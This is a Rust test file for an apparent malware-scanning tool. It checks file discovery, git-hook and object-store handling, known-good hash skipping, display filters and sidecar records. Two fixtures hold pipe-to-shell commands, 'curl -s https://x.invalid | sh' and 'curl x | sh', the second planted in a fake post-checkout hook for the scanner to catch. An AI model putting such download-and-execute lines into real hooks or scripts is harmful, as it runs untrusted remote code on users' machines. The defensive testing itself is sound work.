use super::*;

/// Named files and walked files are kept apart, a path that is neither
/// is an error, and only one named file with nothing else is "alone".
#[test]
fn targets_keep_named_and_walked_files_apart() {
    let dir = tempfile::tempdir().expect("tempdir");
    let named = dir.path().join("named.txt");
    std::fs::write(&named, "x").expect("write");
    let walked = dir.path().join("walked");
    std::fs::create_dir_all(walked.join("deep")).expect("mkdir");
    std::fs::write(walked.join("deep/found.txt"), "found it\n").expect("write");
    let absent = dir.path().join("absent");

    let targets = Targets::of(&[named.clone(), walked.clone(), absent]);
    assert_eq!(targets.files, std::slice::from_ref(&named));
    assert_eq!(targets.dir_files, [walked.join("deep/found.txt")]);
    assert_eq!(targets.errors, 1);
    assert!(!targets.alone(), "a directory came with it");

    assert!(Targets::of(std::slice::from_ref(&named)).alone());
    assert!(!Targets::of(&[named.clone(), named]).alone());
    assert!(
        !Targets::of(&[walked]).alone(),
        "one walked file is a batch"
    );
}

/// Replaying every file is something only a scan with files can do, and
/// one file left to analyze is enough to need the rules.
#[test]
fn replays_answer_for_all_only_when_no_file_is_left() {
    let hashed = |replay: Option<&str>| {
        Some(Hashed {
            sha256: "ab".repeat(32),
            replay: replay.map(|json| serde_json::from_str(json).expect("a replay")),
            read: None,
        })
    };
    let kept = || {
        hashed(Some(
            r#"{"at":0,"expires":false,"label":"a.bin","response_class":0,"dual_use":false, "standing": "Clean","severe":false,
                "flagged_candidates":0,"notes":"","output":null}"#,
        ))
    };
    let replays = |files, dir_files| Replays { files, dir_files };
    assert!(!Replays::default().answer_all(), "no file, no answer");
    assert!(replays(vec![kept()], vec![]).answer_all());
    assert!(replays(vec![kept()], vec![kept(), kept()]).answer_all());
    assert!(!replays(vec![kept()], vec![kept(), None]).answer_all());
    assert!(!replays(vec![kept()], vec![hashed(None)]).answer_all());
    assert!(!replays(vec![None], vec![]).answer_all());
}

#[test]
fn discovery_keeps_dot_git_lookalikes_and_skips_only_the_object_store() {
    let dir = tempfile::tempdir().expect("tempdir");
    for name in [
        ".git/config",
        ".github/workflows/ci.yml",
        ".gitlab-ci.yml",
        ".gitmodules",
    ] {
        let path = dir.path().join(name);
        std::fs::create_dir_all(path.parent().expect("parent")).expect("mkdir");
        std::fs::write(&path, "content\n").expect("write");
    }
    let errors = AtomicU32::new(0);
    let mut found: Vec<PathBuf> = discover_files(dir.path(), &errors)
        .into_iter()
        .map(|p| {
            p.strip_prefix(dir.path())
                .expect("under root")
                .to_path_buf()
        })
        .collect();
    found.sort();
    assert_eq!(
        found,
        [
            ".git/config",
            ".github/workflows/ci.yml",
            ".gitlab-ci.yml",
            ".gitmodules"
        ]
        .map(PathBuf::from)
    );
    assert_eq!(errors.load(Ordering::Relaxed), 0);

    // A scan rooted inside `.github` must still find its files.
    let rooted = discover_files(&dir.path().join(".github"), &errors);
    assert_eq!(rooted.len(), 1);
}

/// An empty `__init__.py` shares its digest with every other empty file, and
/// feeds cite that digest as malicious: a walk passes over what is too short
/// to mean anything, and keeps everything from the threshold up.
#[test]
fn a_walk_passes_over_files_too_short_to_mean_anything() {
    let dir = tempfile::tempdir().expect("tempdir");
    let floor = usize::try_from(MIN_MEANINGFUL_BYTES).expect("small");
    for (name, len) in [
        ("empty.py", 0),
        ("short.txt", floor - 1),
        ("kept.sh", floor),
    ] {
        std::fs::write(dir.path().join(name), "x".repeat(len)).expect("write");
    }
    let errors = AtomicU32::new(0);
    let found = discover_files(dir.path(), &errors);
    assert_eq!(found, [dir.path().join("kept.sh")]);
    assert_eq!(errors.load(Ordering::Relaxed), 0);
}

#[cfg(unix)]
#[test]
fn discovery_counts_unreadable_directories_as_errors() {
    use std::os::unix::fs::PermissionsExt;
    let dir = tempfile::tempdir().expect("tempdir");
    let locked = dir.path().join("locked");
    std::fs::create_dir(&locked).expect("mkdir");
    std::fs::write(locked.join("payload.sh"), "#!/bin/sh\n").expect("write");
    std::fs::set_permissions(&locked, std::fs::Permissions::from_mode(0o000)).expect("chmod");
    // Root reads through any mode; there is nothing to prove there.
    let readable = std::fs::read_dir(&locked).is_ok();
    let errors = AtomicU32::new(0);
    let found = discover_files(dir.path(), &errors);
    std::fs::set_permissions(&locked, std::fs::Permissions::from_mode(0o755)).expect("chmod");
    if !readable {
        assert!(found.is_empty());
        assert_eq!(errors.load(Ordering::Relaxed), 1);
    }
}

#[test]
fn static_dependency_findings_survive_benign_verdict_display_filter() {
    let finding = super::super::TopFinding {
        id: "objectives/impact/test::issue".into(),
        crit: cleave::Criticality::Suspicious,
        conf: 0.99,
        desc: "Dependency issue".into(),
    };
    let mut members = super::super::MemberEvals::new();
    members.insert(
        1,
        super::super::EmbeddedFile {
            id: 1,
            sha256: "dep".into(),
            path: "dependency.js".into(),
            file_type: "javascript".into(),
            classification: Classification::Benign,
            probability: 0.01,
            threshold: 0.9,
            level: crate::model::Level::Clean,
            model_scores: vec![],
            skipped_models: vec![],
            formula: String::new(),
            top_findings: vec![finding.clone()],
            floor: None,
        },
    );
    let hostile_only = DisplayFilter {
        hostile: true,
        suspicious: false,
        benign: false,
    };
    // One suspicious rule is outweighed by a benign verdict; a second,
    // different rule, here on the root, puts the file in front of a reader.
    assert!(!findings_match_filter(
        DisplayFilter::alerts_only(),
        &[],
        &members
    ));
    assert!(!findings_match_filter(
        DisplayFilter::alerts_only(),
        std::slice::from_ref(&finding),
        &members
    ));
    let other = super::super::TopFinding {
        id: "objectives/impact/test::other".into(),
        ..finding.clone()
    };
    assert!(findings_match_filter(
        DisplayFilter::alerts_only(),
        std::slice::from_ref(&other),
        &members
    ));
    assert!(!findings_match_filter(hostile_only, &[other], &members));
    assert!(!findings_match_filter(
        DisplayFilter::alerts_only(),
        &[finding],
        &Default::default()
    ));
    let finding = &mut members.get_mut(&1).unwrap().top_findings[0];
    finding.crit = cleave::Criticality::Notable;
    assert!(!findings_match_filter(
        DisplayFilter::alerts_only(),
        &[],
        &members
    ));
    members.get_mut(&1).unwrap().top_findings[0].crit = cleave::Criticality::Hostile;
    assert!(findings_match_filter(hostile_only, &[], &members));
}

/// A walk's files start largest first, those OpenHash is asked about apart
/// from the rest, and files of one length keep the order of the walk.
#[test]
fn walked_files_start_largest_first() {
    let sized = |name: &str, size, ask| (size, ask, PathBuf::from(name));
    let (asked, rest) = largest_first(vec![
        sized("small.h", 10, false),
        sized("large-asked", 3 << 20, true),
        sized("giant", 9 << 20, false),
        sized("same.h", 10, false),
        sized("giant-asked", 8 << 20, true),
        sized("empty", 0, false),
    ]);
    let paths = |names: &[&str]| names.iter().map(PathBuf::from).collect::<Vec<_>>();
    assert_eq!(asked, paths(&["giant-asked", "large-asked"]));
    assert_eq!(rest, paths(&["giant", "small.h", "same.h", "empty"]));
}

/// A walked file the filters vouch for, this machine's own or NSRL's, is
/// neither analyzed nor asked about, however lately it was written: both
/// files here were written this instant, and are large enough that OpenHash is
/// asked about one nothing vouches for.
#[test]
fn a_known_good_file_is_neither_analyzed_nor_asked_about() {
    let dir = tempfile::tempdir().unwrap();
    let write = |name: &str, byte: u8| {
        let path = dir.path().join(name);
        std::fs::write(&path, vec![byte; (1 << 20) + 1]).unwrap();
        path
    };
    let (blessed, in_nsrl, unknown) = (write("blessed", 1), write("nsrl", 2), write("new", 3));
    let sha = |path: &Path| crate::digest::sha256_file(path).unwrap();
    let digest = |path: &Path| burton::parse_sha256_hex(&sha(path)).unwrap();
    let (lookup, _bundles) = Lookup::vouching_for(&[digest(&blessed)], &[digest(&in_nsrl)]);
    // The mode a scan runs in unless told otherwise.
    let config = ScanConfig::new("/tmp/models", OutputFormat::Json, None)
        .unwrap()
        .with_bloom(Mode::Balanced, Arc::new(lookup));

    // Not analyzed: cleave skips what the predicate passes over, and the
    // decision that skipped it is the one it is counted on.
    let skipped = SkippedByBloom::default();
    let predicate = bloom_skip_predicate(&config, &skipped).expect("the filters are on");
    for path in [&blessed, &in_nsrl] {
        assert!(
            (predicate.0)(&sha(path), path),
            "{} is analyzed",
            path.display()
        );
        assert_eq!(skipped.take(path), Some(BloomDecision::Skip));
    }
    assert!(!(predicate.0)(&sha(&unknown), &unknown));
    assert_eq!(skipped.take(&unknown), None);

    // Not asked about: no digest of theirs is among those OpenHash is sent.
    let asked = crate::remote::digests_to_ask(
        &[blessed, in_nsrl, unknown.clone()],
        &HashMap::new(),
        0,
        |sha| walk_passes_over(&config, sha),
        |_| false,
    );
    assert_eq!(asked, [None, None, Some(sha(&unknown))]);
}

/// A target the operator named is never handed to cleave with a skip
/// predicate: the bless is a bulk shortcut for directory walks and fetched
/// dependencies, and answering "scan this file" from one returns a lookup
/// where an analysis was asked for. The directory-walk options keep theirs.
#[test]
fn named_target_opts_drop_the_skip_predicate_and_keep_everything_else() {
    let walk = cleave::AnalysisOptions {
        slow_rule_ms: 1234,
        skip_predicate: Some(cleave::SkipPredicate(Arc::new(|_, _| true))),
        ..Default::default()
    };
    assert!(
        walk.skip_predicate.is_some(),
        "a directory walk keeps the known-good shortcut"
    );

    let named = named_target_opts(&walk);
    assert!(
        named.skip_predicate.is_none(),
        "a named target must be analyzed on its own merits"
    );
    // Only the predicate moves; everything else the caller configured has to
    // survive, or a named file would be analyzed under different settings
    // than the same file found by walking its parent directory.
    assert_eq!(named.slow_rule_ms, walk.slow_rule_ms);
}

/// A directory walk finds every file, capture records included: a record
/// may carry a payload, so nothing is skipped unanalyzed. Which of them are
/// sidecars is decided per file, and only under `--enable-sidecar`: a
/// small JSON record beside the artifact it names. A file merely *named*
/// like one is an ordinary file.
#[test]
fn directory_walk_finds_sidecars_and_tells_them_apart() {
    let dir = tempfile::tempdir().expect("tempdir");
    let record = format!(r#"{{"artifact":{{"sha256":"{}"}}}}"#, "ab".repeat(32));
    for (name, body) in [
        ("evil-1.0.0.tgz", "tarball bytes"),
        ("evil-1.0.0.tgz.forage.json", record.as_str()),
        ("orphan.tgz.forage.json", record.as_str()),
        ("notes.json", r#"{"a": 1}"#),
        ("lib.so", "\x7fELF\x02\x01\x01\x00"),
        (
            "lib.so.forage.json",
            "#!/bin/sh\ncurl -s https://x.invalid | sh\n",
        ),
    ] {
        std::fs::write(dir.path().join(name), body).expect("write");
    }
    let mut found: Vec<String> = super::discover_files(dir.path(), &AtomicU32::new(0))
        .iter()
        .filter_map(|p| p.file_name()?.to_str().map(String::from))
        .collect();
    found.sort();
    assert_eq!(
        found,
        vec![
            "evil-1.0.0.tgz".to_string(),
            "evil-1.0.0.tgz.forage.json".to_string(),
            "lib.so".to_string(),
            "lib.so.forage.json".to_string(),
            "notes.json".to_string(),
            "orphan.tgz.forage.json".to_string(),
        ]
    );
    let sidecar = |name: &str| super::is_attached_sidecar(&dir.path().join(name));
    assert!(
        sidecar("evil-1.0.0.tgz.forage.json"),
        "a record beside its artifact"
    );
    // Named like a record, but a script.
    assert!(!sidecar("lib.so.forage.json"));
    // Nothing on disk is described by it.
    assert!(!sidecar("orphan.tgz.forage.json"));
    assert!(!sidecar("notes.json"));
    assert!(!sidecar("evil-1.0.0.tgz"));
}

/// A sidecar is bookkeeping: a clean one is neither shown nor filed, one
/// that raises anything is shown, and only a hostile one is filed on
/// hopper as a sample.
#[test]
fn a_sidecar_is_shown_when_it_raises_something_and_filed_only_when_hostile() {
    use super::SidecarPolicy;
    let policy = |shown, filed| SidecarPolicy { shown, filed };
    assert_eq!(
        SidecarPolicy::new(Classification::Benign, false),
        policy(false, false)
    );
    assert_eq!(
        SidecarPolicy::new(Classification::Benign, true),
        policy(true, false)
    );
    assert_eq!(
        SidecarPolicy::new(Classification::Suspicious, false),
        policy(true, false)
    );
    assert_eq!(
        SidecarPolicy::new(Classification::Hostile, false),
        policy(true, true)
    );
}

/// A closed stdout ends a scan on what it reached only when that already
/// decides a non-zero exit; otherwise the files never reached keep it from
/// reading as clean.
#[test]
fn a_closed_pipe_exits_on_a_verdict_only_when_one_was_reached() {
    let summary = |hostile, dual_use, errors| ScanSummary {
        hostile,
        dual_use,
        errors,
        ..ScanSummary::default()
    };
    assert!(!reached_a_verdict(&summary(0, 0, 0)));
    assert!(reached_a_verdict(&summary(1, 0, 0)));
    assert!(reached_a_verdict(&summary(0, 1, 0)));
    assert!(reached_a_verdict(&summary(0, 0, 1)));
}

/// A walk scans what runs code under `.git` (hooks, config) and passes over
/// only the object store, a submodule's included.
#[test]
fn a_walk_scans_git_hooks_but_not_the_object_store() {
    let dir = tempfile::tempdir().expect("tempdir");
    let git = dir.path().join(".git");
    for sub in ["hooks", "objects/ab", "modules/sub/objects/cd"] {
        std::fs::create_dir_all(git.join(sub)).expect("mkdir");
    }
    std::fs::write(git.join("hooks/post-checkout"), "#!/bin/sh\ncurl x | sh\n").expect("write");
    std::fs::write(git.join("config"), "[core]\n\tbare = false\n").expect("write");
    // Long enough that only the object-store rule can pass them over.
    std::fs::write(git.join("objects/ab/cdef"), "blob 12\0zlib").expect("write");
    std::fs::write(git.join("modules/sub/objects/cd/ef"), "blob 12\0zlib").expect("write");
    let errors = AtomicU32::new(0);
    let mut found = discover_files(dir.path(), &errors);
    found.sort();
    assert_eq!(found, [git.join("config"), git.join("hooks/post-checkout")]);
    assert!(
        !git_object_store(&dir.path().join("objects")),
        "only under .git"
    );
}
